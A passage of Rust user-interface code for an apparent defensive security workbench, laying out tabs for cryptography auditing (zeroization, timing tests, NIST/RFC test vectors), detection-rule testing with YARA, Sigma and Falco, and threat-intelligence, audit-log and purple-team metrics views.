                        .gap(space::XS)
                        .align(Align::Center)
                        .child(
                            ui::button(
                                cx,
                                "blue-crypto-zeroize-vuln",
                                "Load Unwiped Sample",
                                Kind::Quiet,
                            )
                            .on_press(|s: &mut App, _| {
                                s.blue_crypto.zeroize_input = sample_zeroization_source(false);
                                run_zeroization_audit_action(s);
                            })
                            .build(cx),
                        )
                        .child(
                            ui::button(
                                cx,
                                "blue-crypto-zeroize-safe",
                                "Load Zeroizing Guard",
                                Kind::Ghost,
                            )
                            .on_press(|s: &mut App, _| {
                                s.blue_crypto.zeroize_input = sample_zeroization_source(true);
                                run_zeroization_audit_action(s);
                            })
                            .build(cx),
                        ),
                )
                .child(
                    ui::text::body(
                        t,
                        "Static source scanner flagging secret/key buffers missing Zeroize/explicit_bzero or using elidable memset.",
                    )
                    .color(t.colors.text_muted),
                );
            CodeEditor::new(
                "blue-crypto-zeroize-input",
                "Cryptographic source code",
                st.zeroize_input.as_str(),
            )
            .language("rust")
            .on_change(|s: &mut App, _, v| s.blue_crypto.zeroize_input = v)
        }
    };

    if let Some(err) = &st.crypto_error {
        left_scroll = left_scroll
            .child(Banner::callout("blue-crypto-audit-error", Tone::Danger, err.clone()).build(cx));
    }

    // The timing form is taller than a short pane: it shares the height with the editor and
    // scrolls; the other tools' controls keep their height.
    left_scroll = if st.crypto_tool == CryptoTool::NonceAndTiming {
        left_scroll.grow(1.0).h(0.0).scroll_y()
    } else {
        left_scroll.shrink(0.0)
    };

    let left_col = col()
        .key("blue-crypto-audit-left")
        .child(ui::section_header(
            cx,
            "blue-crypto-audit-input-head",
            "Applied Cryptography Inputs (W16)",
            std::iter::empty::<El<App>>(),
        ))
        .child(left_scroll)
        .child(ui::divider(t))
        .child(ui::code_editor(cx, "blue-crypto-audit-editor", editor));

    // Right column: Metrics, Welch's t-test, Findings, and NIST/RFC KAT suite
    let mut right_scroll = col()
        .key("blue-crypto-audit-report-scroll")
        .w_full()
        .grow(1.0)
        .h(0.0)
        .scroll_y()
        .pad_xy(tk.inset, tk.block)
        .gap(tk.block);

    let findings_tone = if st.crypto_findings.is_empty() {
        Tone::Success
    } else if st.crypto_findings.iter().any(|f| {
        matches!(
            f.severity,
            CryptoAuditSeverity::Critical | CryptoAuditSeverity::High
        )
    }) {
        Tone::Danger
    } else {
        Tone::Warning
    };

    let (timing_val, timing_cap, timing_tone) = match &st.timing_report {
        Some(tr) => {
            let v = TimingVerdict::of(tr);
            (v.value, v.caption, v.tone)
        }
        None => (
            "N/A".to_string(),
            "Run Welch's t-test".to_string(),
            Tone::Neutral,
        ),
    };

    let (kat_val, kat_cap, kat_tone) = match &st.kat_report {
        Some(kat) => (
            format!("{}/{}", kat.passed, kat.total),
            if kat.all_passed {
                "All NIST/RFC KATs passed".to_string()
            } else {
                format!("{} vector(s) failed", kat.failed)
            },
            if kat.all_passed {
                Tone::Success
            } else {
                Tone::Danger
            },
        ),
        None => (
            "Pending".to_string(),
            "Click Run NIST/RFC KATs".to_string(),
            Tone::Neutral,
        ),
    };

    right_scroll = right_scroll.child(stats(
        "blue-crypto-metrics",
        [
            metric_tile(
                cx,
                "blue-crypto-metric-findings",
                "Audit Findings",
                st.crypto_findings.len().to_string(),
                "Active verifier output".to_string(),
                findings_tone,
            ),
            metric_tile(
                cx,
                "blue-crypto-metric-timing",
                "Welch's t-test",
                timing_val,
                timing_cap,
                timing_tone,
            ),
            metric_tile(
                cx,
                "blue-crypto-metric-kat",
                "NIST/RFC KATs",
                kat_val,
                kat_cap,
                kat_tone,
            ),
        ],
    ));

    if let Some(tr) = &st.timing_report {
        right_scroll = right_scroll.child(
            col()
                .key("blue-crypto-timing-report")
                .w_full()
                .gap(space::XS)
                .child(
                    wrap_row()
                        .gap(space::XS)
                        .align(Align::Center)
                        .child(ui::text::body_strong(
                            t,
                            "Welch's t-test Statistical Summary",
                        ))
                        .child({
                            let v = TimingVerdict::of(tr);
                            ui::tag(cx, v.tag, v.tone)
                        }),
                )
                .child(
                    ui::text::data_muted(
                        t,
                        format!(
                            "base={:.1}ns (n={}) · cand={:.1}ns (n={}) · diff={:+.1}ns · t={:.3} · df={:.1}",
                            tr.baseline_mean_ns,
                            tr.baseline_count,
                            tr.candidate_mean_ns,
                            tr.candidate_count,
                            tr.mean_diff_ns,
                            tr.welch_t,
                            tr.degrees_of_freedom
                        ),
                    )
                    .min_w(0.0)
                    .tooltip(format!(
                        "Baseline mean {:.2} ns vs Candidate mean {:.2} ns (Welch t = {:.4}, df = {:.2}, threshold = {:.1})",
                        tr.baseline_mean_ns,
                        tr.candidate_mean_ns,
                        tr.welch_t,
                        tr.degrees_of_freedom,
                        tr.threshold
                    )),
                ),
        );
    }

    right_scroll = right_scroll.child(ui::text::body_strong(
        t,
        format!("Protocol & Crypto Findings ({})", st.crypto_findings.len()),
    ));

    if st.crypto_findings.is_empty() {
        right_scroll = right_scroll.child(ui::empty_state(
            cx,
            "blue-crypto-findings-empty",
            "No cryptographic findings flagged",
            Some("The current sample satisfies all deterministic protocol and hygiene checks."),
            None,
        ));
    } else {
        right_scroll = right_scroll.child(hairline_rows(
            cx,
            "blue-crypto-findings",
            st.crypto_findings
                .iter()
                .enumerate()
                .map(|(idx, finding)| view_crypto_finding_card(cx, idx, finding)),
        ));
    }

    right_scroll = right_scroll.child(ui::divider(t));

    if let Some(kat) = &st.kat_report {
        let mut kat_panel = col()
            .key("blue-crypto-kat-panel")
            .w_full()
            .gap(space::XS)
            .child(
                wrap_row()
                    .gap(space::XS)
                    .align(Align::Center)
                    .child(ui::text::body_strong(
                        t,
                        format!(
                            "Deterministic NIST / RFC Crypto Test Vectors ({}/{})",
                            kat.passed, kat.total
                        ),
                    ))
                    .child(ui::tag(
                        cx,
                        if kat.all_passed {
                            "All pass"
                        } else {
                            "Failure"
                        },
                        if kat.all_passed {
                            Tone::Success
                        } else {
                            Tone::Danger
                        },
                    )),
            );
        kat_panel = kat_panel.child(hairline_rows(
            cx,
            "blue-crypto-kat-rows",
            kat.results.iter().enumerate().map(|(idx, vec_res)| {
                col()
                    .key(format!("blue-crypto-kat-row-{idx}"))
                    .w_full()
                    .align(Align::Start)
                    .gap(space::XXS)
                    .child(
                        wrap_row()
                            .gap(space::XS)
                            .align(Align::Center)
                            .child(ui::tag(
                                cx,
                                if vec_res.passed { "Pass" } else { "Fail" },
                                if vec_res.passed {
                                    Tone::Success
                                } else {
                                    Tone::Danger
                                },
                            ))
                            .child(ui::tag(cx, vec_res.algorithm.clone(), Tone::Neutral))
                            .child(ui::tag(cx, vec_res.standard.clone(), Tone::Neutral))
                            .child(
                                ui::text::data_muted(t, vec_res.id.as_str())
                                    .min_w(0.0)
                                    .tooltip(vec_res.id.clone()),
                            ),
                    )
                    .child(ui::text::body(t, vec_res.detail.as_str()))
            }),
        ));
        right_scroll = right_scroll.child(kat_panel);
    }

    let right_col = col()
        .key("blue-crypto-audit-right")
        .child(ui::section_header(
            cx,
            "blue-crypto-audit-report-head",
            "Verification Report, Timing & KAT Suite",
            std::iter::empty::<El<App>>(),
        ))
        .child(right_scroll);

    if size == Size::Wide {
        row()
            .key("blue-crypto-audit-body")
            .w_full()
            .grow(1.0)
            .h(0.0)
            .child(left_col.w(460.0).shrink(0.0).h_full())
            .child(ui::vdivider(t))
            .child(right_col.grow(1.0).w(0.0).h_full())
    } else {
        col()
            .key("blue-crypto-audit-body")
            .w_full()
            .grow(1.0)
            .h(0.0)
            .child(left_col.h(320.0).shrink(0.0))
            .child(ui::divider(t))
            .child(right_col.grow(1.0).h(0.0))
    }
}

fn view_crypto_finding_card(cx: &Cx, idx: usize, finding: &CryptoAuditFinding) -> El<App> {
    let t = cx.theme();
    let mut tags = wrap_row()
        .gap(space::XS)
        .align(Align::Center)
        .child(ui::tag(
            cx,
            crypto_severity_label(finding.severity),
            crypto_severity_tone(finding.severity),
        ))
        .child(ui::tag(cx, finding.cwe.clone(), Tone::Neutral))
        .child(ui::tag(
            cx,
            crypto_category_label(finding.category),
            Tone::Neutral,
        ));
    if let Some(loc) = &finding.location {
        tags = tags.child(ui::tag(cx, truncate_chars(loc, 32), Tone::Neutral));
    }
    col()
        .key(format!("blue-crypto-finding-{idx}"))
        .w_full()
        .align(Align::Start)
        .gap(space::XS)
        .child(tags)
        .child(
            ui::text::body_strong(t, finding.title.as_str())
                .min_w(0.0)
                .tooltip(finding.title.clone()),
        )
        .child(ui::text::body(t, finding.detail.as_str()))
        .child(
            ui::text::body(t, format!("Remediation: {}", finding.remediation))
                .color(t.colors.text_muted),
        )
}

// ---- Tab 2: Detection-as-Code (W17) -------------------------------------------------------

fn view_detection_tab(app: &App, cx: &Cx, size: Size) -> El<App> {
    let t = cx.theme();
    let tk = Tokens::of(t);
    let st = &app.blue_crypto;

    let engine_select = ui::select("blue-crypto-det-engine", "Rule engine")
        .options(DETECTION_ENGINE_LABELS)
        .selected(Some(detection_kind_index(st.det_kind)))
        .open(st.det_kind_open)
        .on_open(|s, open| s.blue_crypto.det_kind_open = open)
        .on_choose(|s, idx| switch_detection_engine_action(s, detection_kind_from_index(idx)))
        .max_w(200.0)
        .build(cx);

    let engine_buttons = wrap_row()
        .gap(space::XS)
        .align(Align::Center)
        .child(
            ui::button(cx, "blue-crypto-det-engine-yara", "YARA", Kind::Ghost)
                .on_press(|s: &mut App, _| {
                    switch_detection_engine_action(s, DetectionRuleKind::Yara)
                })
                .build(cx),
        )
        .child(
            ui::button(cx, "blue-crypto-det-engine-sigma", "Sigma", Kind::Ghost)
                .on_press(|s: &mut App, _| {
                    switch_detection_engine_action(s, DetectionRuleKind::Sigma)
                })
                .build(cx),
        )
        .child(
            ui::button(cx, "blue-crypto-det-engine-falco", "Falco", Kind::Ghost)
                .on_press(|s: &mut App, _| {
                    switch_detection_engine_action(s, DetectionRuleKind::Falco)
                })
                .build(cx),
        );

    let mut left_scroll = col()
        .key("blue-crypto-det-input-scroll")
        .w_full()
        .shrink(0.0)
        .pad_xy(tk.inset, tk.block)
        .gap(tk.block)
        .child(
            wrap_row()
                .gap(space::SM)
                .align(Align::Center)
                .child(engine_select)
                .child(engine_buttons),
        );

    if let Some(err) = &st.det_error {
        left_scroll = left_scroll
            .child(Banner::callout("blue-crypto-det-error", Tone::Danger, err.clone()).build(cx));
    }

    let rule_lang = match st.det_kind {
        DetectionRuleKind::Sigma | DetectionRuleKind::Falco => "yaml",
        DetectionRuleKind::Yara => "text",
    };
    let left_col = col()
        .key("blue-crypto-det-left")
        .child(ui::section_header(
            cx,
            "blue-crypto-det-input-head",
            "Detection-as-Code Rule & Fixtures (W17)",
            std::iter::empty::<El<App>>(),
        ))
        .child(left_scroll)
        .child(ui::divider(t))
        .child(ui::section_header(
            cx,
            "blue-crypto-det-rule-head",
            "Rule Source",
            std::iter::empty::<El<App>>(),
        ))
        .child(ui::code_editor(
            cx,
            "blue-crypto-det-rule-code",
            CodeEditor::new(
                "blue-crypto-det-rule",
                "Detection rule source",
                st.det_rule_input.as_str(),
            )
            .language(rule_lang)
            .on_change(|s: &mut App, _, v| s.blue_crypto.det_rule_input = v),
        ))
        .child(ui::divider(t))
        .child(ui::section_header(
            cx,
            "blue-crypto-det-fixtures-head",
            "Positive & Benign Test Fixtures (JSON)",
            std::iter::empty::<El<App>>(),
        ))
        .child(ui::code_editor(
            cx,
            "blue-crypto-det-fixtures-code",
            CodeEditor::new(
                "blue-crypto-det-fixtures",
                "Detection test cases JSON",
                st.det_fixtures_input.as_str(),
            )
            .language("json")
            .on_change(|s: &mut App, _, v| s.blue_crypto.det_fixtures_input = v),
        ));

    // Right column: Pass/Fail, TP/FP/TN/FN, Precision/Recall, Per-Case Results, Rule Pack Export
    let mut right_scroll = col()
        .key("blue-crypto-det-report-scroll")
        .w_full()
        .grow(1.0)
        .h(0.0)
        .scroll_y()
        .pad_xy(tk.inset, tk.block)
        .gap(tk.block);

    if let Some(rep) = &st.det_report {
        right_scroll = right_scroll
            .child(stats(
                "blue-crypto-det-metrics",
                [
                    metric_tile(
                        cx,
                        "blue-crypto-det-status",
                        "Suite Status",
                        if rep.passed {
                            "Pass".to_string()
                        } else {
                            "Fail".to_string()
                        },
                        truncate_chars(&rep.rule_name, 26),
                        if rep.passed {
                            Tone::Success
                        } else {
                            Tone::Danger
                        },
                    ),
                    metric_tile(
                        cx,
                        "blue-crypto-det-confusion",
                        "Confusion Matrix",
                        format!("TP {} · FP {}", rep.tp, rep.fp),
                        format!("TN {} · FN {}", rep.tn, rep.fn_count),
                        if rep.fp == 0 && rep.fn_count == 0 {
                            Tone::Success
                        } else {
                            Tone::Warning
                        },
                    ),
                    metric_tile(
                        cx,
                        "blue-crypto-det-pr",
                        "Precision / Recall",
                        format!("{:.0}% / {:.0}%", rep.precision * 100.0, rep.recall * 100.0),
                        format!("{} total fixture(s)", rep.total_cases),
                        Tone::Neutral,
                    ),
                ],
            ))
            .child(ui::text::body_strong(
                t,
                format!("Fixture Evaluation ({})", rep.case_results.len()),
            ));

        let cases = rep.case_results.iter().enumerate().map(|(idx, cr)| {
            let mut tags = wrap_row()
                .gap(space::XS)
                .align(Align::Center)
                .child(ui::tag(
                    cx,
                    if cr.correct { "Correct" } else { "Mismatch" },
                    if cr.correct {
                        Tone::Success
                    } else {
                        Tone::Danger
                    },
                ))
                .child(ui::tag(
                    cx,
                    if cr.expected_match {
                        "expect: match"
                    } else {
                        "expect: benign"
                    },
                    Tone::Neutral,
                ))
                .child(ui::tag(
                    cx,
                    if cr.actual_match {
                        "actual: matched"
                    } else {
                        "actual: silent"
                    },
                    if cr.actual_match == cr.expected_match {
                        Tone::Neutral
                    } else {
                        Tone::Danger
                    },
                ));
            for ind in &cr.matched_indicators {
                tags = tags.child(ui::tag(cx, truncate_chars(ind, 28), Tone::Neutral));
            }
            col()
                .key(format!("blue-crypto-det-case-{idx}"))
                .w_full()
                .align(Align::Start)
                .gap(space::XXS)
                .child(
                    ui::text::body_strong(t, cr.case_id.as_str())
                        .min_w(0.0)
                        .tooltip(cr.case_id.clone()),
                )
                .child(tags)
        });
        right_scroll = right_scroll.child(hairline_rows(cx, "blue-crypto-det-cases", cases));
    } else {
        right_scroll = right_scroll.child(ui::empty_state(
            cx,
            "blue-crypto-det-empty",
            "No detection suite run yet",
            Some("Choose YARA, Sigma, or Falco and press Run Test Suite."),
            None,
        ));
    }

    right_scroll = right_scroll.child(ui::divider(t));

    if let Some(pack) = &st.det_pack {
        let (export_text, export_lang) = match st.det_export_format {
            ExportFormat::SigmaYaml => (pack.sigma_yaml.clone(), "yaml"),
            ExportFormat::Kql => (pack.kql_query.clone(), "text"),
            ExportFormat::Spl => (pack.spl_query.clone(), "text"),
        };
        let export_copy = export_text.clone();
        let editor = CodeEditor::new(
            "blue-crypto-det-export-editor",
            "Exported detection rule pack",
            export_text,
        )
        .language(export_lang)
        .read_only(true)
        .min_height(160.0);

        let format_tabs = ui::segmented(
            "blue-crypto-det-export-fmt",
            "Export query format",
            EXPORT_FORMAT_LABELS,
        )
        .selected(Some(st.det_export_format.index()))
        .on_select(|s, _, idx| s.blue_crypto.det_export_format = ExportFormat::from_index(idx))
        .build(cx);

        right_scroll = right_scroll.child(
            col()
                .key("blue-crypto-det-pack")
                .w_full()
                .gap(space::SM)
                .child(
                    wrap_row()
                        .gap(space::SM)
                        .align(Align::Center)
                        .child(ui::text::body_strong(t, "Git-Ready SIEM / EDR Export"))
                        .child(ui::tag(cx, pack.rule_id.clone(), Tone::Neutral))
                        .child(format_tabs)
                        .child(
                            ui::button(
                                cx,
                                "blue-crypto-det-copy-export",
                                "Copy Query",
                                Kind::Ghost,
                            )
                            .icon(Builtin::Copy)
                            .on_press(move |s: &mut App, act: &mut Act| {
                                act.copy(export_copy.clone());
                                s.toast(Tone::Success, "Copied exported detection query.");
                            })
                            .build(cx),
                        ),
                )
                .child(col().w_full().h(190.0).child(ui::code_editor(
                    cx,
                    "blue-crypto-det-export-code",
                    editor,
                ))),
        );
    }

    let right_col = col()
        .key("blue-crypto-det-right")
        .child(ui::section_header(
            cx,
            "blue-crypto-det-report-head",
            "Confusion Matrix, Fixtures & SIEM Export",
            std::iter::empty::<El<App>>(),
        ))
        .child(right_scroll);

    if size == Size::Wide {
        row()
            .key("blue-crypto-det-body")
            .w_full()
            .grow(1.0)
            .h(0.0)
            .child(left_col.w(470.0).shrink(0.0).h_full())
            .child(ui::vdivider(t))
            .child(right_col.grow(1.0).w(0.0).h_full())
    } else {
        col()
            .key("blue-crypto-det-body")
            .w_full()
            .grow(1.0)
            .h(0.0)
            .child(left_col.h(340.0).shrink(0.0))
            .child(ui::divider(t))
            .child(right_col.grow(1.0).h(0.0))
    }
}

// ---- Tab 3: CTI & Forensics ---------------------------------------------------------------

fn view_cti_forensics_tab(app: &App, cx: &Cx, size: Size) -> El<App> {
    let t = cx.theme();
    let tk = Tokens::of(t);
    let st = &app.blue_crypto;

    // Left column: KEV + STIX inputs, Audit log selector/input, Purple MTTD input
    let audit_select = ui::select("blue-crypto-audit-src", "Audit log source")
        .options(AUDIT_SOURCE_LABELS)
        .selected(Some(audit_source_index(st.audit_source)))
        .open(st.audit_source_open)
        .on_open(|s, open| s.blue_crypto.audit_source_open = open)
        .on_choose(|s, idx| switch_audit_source_action(s, audit_source_from_index(idx)))
        .max_w(210.0)
        .build(cx);

    // One scroll of sections: each a padded block of controls over its editor wells, edge to edge.
    let block = || col().w_full().pad_xy(tk.inset, tk.block).gap(tk.block);
    let mut left_scroll = col()
        .key("blue-crypto-cti-input-scroll")
        .w_full()
        .grow(1.0)
        .h(0.0)
        .scroll_y()
        .child(
            block().child(
                wrap_row()
                    .gap(space::SM)
                    .align(Align::Center)
                    .child(ui::text::body_strong(t, "CISA KEV + STIX 2.1 Bundle"))
                    .child(
                        ui::chip_toggle(
                            cx,
                            "blue-crypto-cti-sample-toggle",
                            "Include Sample Target",
                            st.cti_include_sample_target,
                        )
                        .on_change(|s: &mut App, _, on| {
                            s.blue_crypto.cti_include_sample_target = on;
                            correlate_cti_action(s, true);
                        })
                        .build(cx),
                    )
                    .child(
                        ui::button(
                            cx,
                            "blue-crypto-cti-correlate",
                            "Correlate CTI",
                            Kind::Quiet,
                        )
                        .icon(Builtin::Search)
                        .on_press(|s: &mut App, _| correlate_cti_action(s, true))
                        .build(cx),
                    ),
            ),
        )
        .child(ui::divider(t))
        .child(ui::section_header(
            cx,
            "blue-crypto-kev-input-head",
            "CISA KEV JSON",
            std::iter::empty::<El<App>>(),
        ))
        .child(editor_well(
            cx,
            "blue-crypto-kev-input-code",
            CodeEditor::new(
                "blue-crypto-kev-input",
                "CISA KEV JSON",
                st.kev_input.as_str(),
            )
            .language("json")
            .on_change(|s: &mut App, _, v| s.blue_crypto.kev_input = v),
        ))
        .child(ui::divider(t))
        .child(ui::section_header(
            cx,
            "blue-crypto-stix-input-head",
            "STIX 2.1 Bundle JSON",
            std::iter::empty::<El<App>>(),
        ))
        .child(editor_well(
            cx,
            "blue-crypto-stix-input-code",
            CodeEditor::new(
                "blue-crypto-stix-input",
                "STIX 2.1 Bundle JSON",
                st.stix_input.as_str(),
            )
            .language("json")
            .on_change(|s: &mut App, _, v| s.blue_crypto.stix_input = v),
        ));

    if let Some(err) = &st.cti_error {
        left_scroll =
            left_scroll.child(block().child(
                Banner::callout("blue-crypto-cti-error", Tone::Danger, err.clone()).build(cx),
            ));
    }

    let mut audit_block = block()
        .child(ui::text::body_strong(
            t,
            "Audit-Log Compromise Assessment (DFIR)",
        ))
        .child(
            wrap_row()
                .gap(space::XS)
                .align(Align::Center)
                .child(audit_select)
                .child(
                    ui::button(cx, "blue-crypto-audit-src-okta", "Okta", Kind::Ghost)
                        .on_press(|s: &mut App, _| {
                            switch_audit_source_action(s, AuditLogSource::Okta)
                        })
                        .build(cx),
                )
                .child(
                    ui::button(cx, "blue-crypto-audit-src-entra", "Entra ID", Kind::Ghost)
                        .on_press(|s: &mut App, _| {
                            switch_audit_source_action(s, AuditLogSource::EntraId)
                        })
                        .build(cx),
                )
                .child(
                    ui::button(cx, "blue-crypto-audit-src-github", "GitHub", Kind::Ghost)
                        .on_press(|s: &mut App, _| {
                            switch_audit_source_action(s, AuditLogSource::GitHub)
                        })
                        .build(cx),
                )
                .child(
                    ui::button(cx, "blue-crypto-audit-run", "Assess Logs", Kind::Quiet)
                        .icon(Builtin::Play)
                        .on_press(|s: &mut App, _| run_audit_assessment_action(s, true))
                        .build(cx),
                ),
        );
    if let Some(err) = &st.audit_error {
        audit_block = audit_block
            .child(Banner::callout("blue-crypto-audit-err", Tone::Danger, err.clone()).build(cx));
    }

    let mut purple_block = block().child(ui::text::body_strong(
        t,
        "Purple-Team ATT&CK Simulation Events (JSON)",
    ));
    if let Some(err) = &st.purple_error {
        purple_block = purple_block
            .child(Banner::callout("blue-crypto-purple-err", Tone::Danger, err.clone()).build(cx));
    }

    left_scroll = left_scroll
        .child(ui::divider(t))
        .child(audit_block)
        .child(ui::divider(t))
        .child(editor_well(
            cx,
            "blue-crypto-audit-input-code",
            CodeEditor::new(
                "blue-crypto-audit-input",
                "Audit log JSON or JSONL",
                st.audit_input.as_str(),
            )
            .language("json")
            .on_change(|s: &mut App, _, v| s.blue_crypto.audit_input = v),
        ))
        .child(ui::divider(t))
        .child(purple_block)
        .child(ui::divider(t))
        .child(editor_well(
            cx,
            "blue-crypto-purple-input-code",
            CodeEditor::new(
                "blue-crypto-purple-input",
                "PurpleSimulationEvent JSON array",
                st.purple_input.as_str(),
            )
            .language("json")
            .on_change(|s: &mut App, _, v| s.blue_crypto.purple_input = v),
        ));

    let left_col = col()
        .key("blue-crypto-cti-left")
        .child(ui::section_header(
            cx,
            "blue-crypto-cti-input-head",
            "CTI Feeds, Audit Logs & Purple Telemetry",
            std::iter::empty::<El<App>>(),
        ))
        .child(left_scroll);

    // Right column: CTI Correlation, Compromise Assessment Findings, Purple ATT&CK MTTD
    let mut right_scroll = col()
        .key("blue-crypto-cti-report-scroll")
        .w_full()
        .grow(1.0)
        .h(0.0)
        .scroll_y()
        .pad_xy(tk.inset, tk.block)
        .gap(tk.block);

    let stix_ioc_count = st.stix_summary.as_ref().map_or(0, |s| s.iocs.len());
    let stix_actors = st
        .stix_summary
        .as_ref()
        .map_or(0, |s| s.threat_actors.len());
    let kev_hits = st.cti_report.as_ref().map_or(0, |r| r.kev_hit_count);
    let ioc_hits = st.cti_report.as_ref().map_or(0, |r| r.stix_ioc_hit_count);

    right_scroll = right_scroll
        .child(ui::text::body_strong(
            t,
            "CTI Ingestion & Workspace Correlation",
        ))
        .child(stats(
            "blue-crypto-cti-metrics",
            [
                metric_tile(
                    cx,
                    "blue-crypto-cti-kev-tile",
                    "KEV Catalog",
                    format!("{} CVEs", st.kev_entries.len()),
                    format!("{kev_hits} correlated hit(s)"),
                    if kev_hits > 0 {
                        Tone::Danger
                    } else {
                        Tone::Neutral
                    },
                ),
                metric_tile(
                    cx,
                    "blue-crypto-cti-stix-tile",
                    "STIX 2.1 Bundle",
                    format!("{stix_ioc_count} IOCs"),
                    format!("{stix_actors} actor(s) · {ioc_hits} hit(s)"),
                    if ioc_hits > 0 {
                        Tone::Warning
                    } else {
                        Tone::Neutral
                    },
                ),
                metric_tile(
                    cx,
                    "blue-crypto-cti-ws-tile",
                    "Workspace Scope",
                    format!("{} assets", st.workspace_asset_count),
                    format!("{} stored finding(s)", st.workspace_finding_count),
                    Tone::Neutral,
                ),
            ],
        ));

    if let Some(corr) = &st.cti_report {
        if corr.matched_findings.is_empty() && corr.matched_assets.is_empty() {
            right_scroll = right_scroll.child(
                ui::text::body(
                    t,
                    "No workspace assets or findings currently match the ingested KEV CVEs / STIX IOCs (toggle Include Sample Target to test priority boosts).",
                )
                .color(t.colors.text_muted),
            );
        } else {
            let finding_rows = corr.matched_findings.iter().enumerate().map(|(idx, mf)| {
                col()
                    .key(format!("blue-crypto-cti-finding-{idx}"))
                    .w_full()
                    .align(Align::Start)
                    .gap(space::XXS)
                    .child(
                        wrap_row()
                            .gap(space::XS)
                            .align(Align::Center)
                            .child(ui::tag(
                                cx,
                                format!(
                                    "score {}/100 (+{})",
                                    mf.recommended_priority_score, mf.priority_boost
                                ),
                                Tone::Danger,
                            ))
                            .child(ui::tag(
                                cx,
                                if mf.ransomware_linked {
                                    "KEV ransomware"
                                } else if mf.in_kev {
                                    "CISA KEV"
                                } else {
                                    "STIX match"
                                },
                                Tone::Warning,
                            ))
                            .child(ui::tag(cx, mf.finding_id.clone(), Tone::Neutral)),
                    )
                    .child(
                        ui::text::body_strong(t, mf.title.as_str())
                            .min_w(0.0)
                            .tooltip(mf.title.clone()),
                    )
            });
            let asset_rows = corr.matched_assets.iter().enumerate().map(|(idx, ma)| {
                col()
                    .key(format!("blue-crypto-cti-asset-{idx}"))
                    .w_full()
                    .align(Align::Start)
                    .gap(space::XXS)
                    .child(
                        wrap_row()
                            .gap(space::XS)
                            .align(Align::Center)
                            .child(ui::tag(
                                cx,
                                format!("asset boost +{}", ma.priority_boost),
                                Tone::Warning,
                            ))
                            .child(ui::tag(cx, ma.asset_id.clone(), Tone::Neutral)),
                    )
                    .child(
                        ui::text::body_strong(t, ma.asset_label.as_str())
                            .min_w(0.0)
                            .tooltip(ma.asset_label.clone()),
                    )
            });
            right_scroll = right_scroll.child(hairline_rows(
                cx,
                "blue-crypto-cti-matches",
                finding_rows.chain(asset_rows),
            ));
        }
    }

    right_scroll = right_scroll.child(ui::divider(t));

    // Compromise Assessment Section
    if let Some(ca) = &st.audit_report {
        let mut tech_row = wrap_row()
            .key("blue-crypto-audit-techniques")
            .gap(space::XS)
            .align(Align::Center)
            .child(ui::text::body_strong(
                t,
                format!("Compromise Assessment ({})", ca.source),
            ))
            .child(ui::tag(
                cx,
                format!("Risk {}/100", ca.risk_score),
                if ca.risk_score >= 70 {
                    Tone::Danger
                } else if ca.risk_score > 0 {
                    Tone::Warning
                } else {
                    Tone::Success
                },
            ));
        for tech in &ca.attack_techniques_observed {
            tech_row = tech_row.child(ui::tag(cx, tech.clone(), Tone::Neutral));
        }

        let timeline_caption = st.audit_timeline.as_ref().map_or_else(
            || ca.summary.clone(),
            |tl| {
                format!(
                    "{} ({} unique actor(s), {} source IP(s))",
                    ca.summary, tl.unique_actors, tl.unique_source_ips
                )
            },
        );

        right_scroll = right_scroll.child(
            col()
                .w_full()
                .align(Align::Start)
                .gap(tk.block)
                .child(tech_row)
                .child(ui::text::body(t, timeline_caption)),
        );

        let audit_rows = ca.findings.iter().enumerate().map(|(idx, cf)| {
            let mut tags = wrap_row()
                .gap(space::XS)
                .align(Align::Center)
                .child(ui::tag(
                    cx,
                    forensic_severity_label(cf.severity),
                    forensic_severity_tone(cf.severity),
                ))
                .child(ui::tag(cx, cf.id.clone(), Tone::Neutral))
                .child(ui::tag(cx, cf.actor.clone(), Tone::Neutral));
            for tech in &cf.attack_techniques {
                tags = tags.child(ui::tag(cx, tech.clone(), Tone::Neutral));
            }
            col()
                .key(format!("blue-crypto-audit-finding-{idx}"))
                .w_full()
                .align(Align::Start)
                .gap(space::XS)
                .child(tags)
                .child(
                    ui::text::body_strong(t, cf.title.as_str())
                        .min_w(0.0)
                        .tooltip(cf.title.clone()),
                )
                .child(ui::text::body(t, cf.summary.as_str()))
                .child(
                    ui::text::body(t, format!("Containment: {}", cf.recommended_containment))
                        .color(t.colors.text_muted),
                )
        });
        right_scroll =
            right_scroll.child(hairline_rows(cx, "blue-crypto-audit-findings", audit_rows));
    }

    right_scroll = right_scroll.child(ui::divider(t));

    // Purple-Team ATT&CK MTTD Summary
    if let Some(mttd) = &st.purple_report {
        let med_str = mttd
            .median_mttd_secs
            .map_or_else(|| "N/A".to_string(), |v| format!("{v:.0}s"));
        let p95_str = mttd
            .p95_mttd_secs
            .map_or_else(|| "N/A".to_string(), |v| format!("{v:.0}s"));

        right_scroll = right_scroll
            .child(ui::text::body_strong(t, "Purple-Team ATT&CK MTTD Summary"))
            .child(stats(
                "blue-crypto-purple-metrics",
                [
                    metric_tile(
                        cx,
                        "blue-crypto-purple-rate",
                        "Detection Rate",
                        format!("{:.0}%", mttd.detection_rate * 100.0),
                        format!(
                            "{}/{} detected",
                            mttd.detected_simulations, mttd.total_simulations
                        ),
                        if mttd.missed_simulations == 0 {
                            Tone::Success
                        } else {
                            Tone::Warning
                        },
                    ),
                    metric_tile(
                        cx,
                        "blue-crypto-purple-mttd",
                        "Median / p95 MTTD",
                        format!("{med_str} / {p95_str}"),
                        "Time from execution to alert".to_string(),
                        Tone::Neutral,
                    ),
                    metric_tile(
                        cx,
                        "blue-crypto-purple-blind",
                        "ATT&CK Blind Spots",
                        mttd.blind_spots.len().to_string(),
                        if mttd.blind_spots.is_empty() {
                            "Full technique coverage".to_string()
                        } else {
                            mttd.blind_spots.join(", ")
                        },
                        if mttd.blind_spots.is_empty() {
                            Tone::Success
                        } else {
                            Tone::Danger
                        },
                    ),
                ],
            ));

        let tech_rows = mttd.per_technique.iter().enumerate().map(|(idx, tech)| {
            let med = tech
                .median_mttd_secs
                .map_or_else(|| "—".to_string(), |v| format!("{v:.0}s"));
            let p95 = tech
                .p95_mttd_secs
                .map_or_else(|| "—".to_string(), |v| format!("{v:.0}s"));
            col()
                .key(format!("blue-crypto-purple-tech-{idx}"))
                .w_full()
                .align(Align::Start)
                .gap(space::XXS)
                .child(
                    wrap_row()
                        .gap(space::XS)
                        .align(Align::Center)
                        .child(ui::tag(
                            cx,
                            tech.attack_technique_id.clone(),
                            if tech.is_blind_spot {
                                Tone::Danger
                            } else {
                                Tone::Neutral
                            },
                        ))
                        .child(ui::tag(
                            cx,
                            if tech.is_blind_spot {
                                "Blind spot".to_string()
                            } else {
                                format!("{:.0}% detected", tech.detection_rate * 100.0)
                            },
